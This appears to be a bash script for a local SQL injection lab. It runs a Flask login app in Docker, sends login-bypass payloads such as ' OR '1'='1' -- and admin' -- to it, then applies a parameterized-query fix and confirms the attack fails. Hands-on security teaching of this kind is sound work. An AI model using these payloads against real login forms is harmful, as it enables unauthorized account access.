#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"
source ../../common/lib.sh

PORT="${PORT:-8084}"
NAME=sqli
URL="http://localhost:$PORT"
IMG=python:3-slim

run_app() {  # $@ = extra docker options, e.g. -e FIXED=1
  docker run -d --name "$NAME" "$@" -p "$PORT:5000" -v "$PWD/app.py:/app/app.py:ro" -w /app "$IMG" \
    sh -c "pip install -q flask && flask --app app run --host 0.0.0.0"
  echo "Waiting for Flask to install (about 15 seconds)..."
  wait_http "$URL/login" 120
}

case "${1:-help}" in
  start)
    need docker curl
    run_app
    say "3a. A correct login"
    curl -s -d 'username=alice&password=alicepw' "$URL/login"
    say "3b. A wrong password"
    curl -s -o /dev/null -w '%{http_code}\n' -d 'username=alice&password=wrong' "$URL/login"
    echo "Expected: Alice's note, then 401."
    ;;
  attack)
    say "4a. First payload WITHOUT the comment marker"
    curl -s -o /dev/null -w '%{http_code}\n' --data-urlencode "username=' OR '1'='1'" -d 'password=x' "$URL/login"
    echo "Expected: 401. The password check is still there."
    say "4b. Same payload WITH the comment marker (--)"
    curl -s --data-urlencode "username=' OR '1'='1' --" -d 'password=x' "$URL/login"
    say "4c. Target the admin account"
    curl -s --data-urlencode "username=admin' --" -d 'password=x' "$URL/login"
    echo "Expected: logged in as admin, without knowing admin's password."
    ;;
  fix)
    docker rm -f "$NAME"
    run_app -e FIXED=1
    echo "Fixed app is up (parameterized queries). Now run: ./lab.sh verify"
    ;;
  verify)
    say "5c. Repeat the admin attack"
    curl -s -o /dev/null -w '%{http_code}\n' --data-urlencode "username=admin' --" -d 'password=x' "$URL/login"
    say "5d. A legitimate login still works"
    curl -s -d 'username=alice&password=alicepw' "$URL/login"
    echo "Expected: 401, then Alice's note."
    ;;
  cleanup)
    docker rm -f "$NAME"
    ;;
  *)
    echo "Usage: [PORT=8090] ./lab.sh start | attack | fix | verify | cleanup"
    ;;
esac
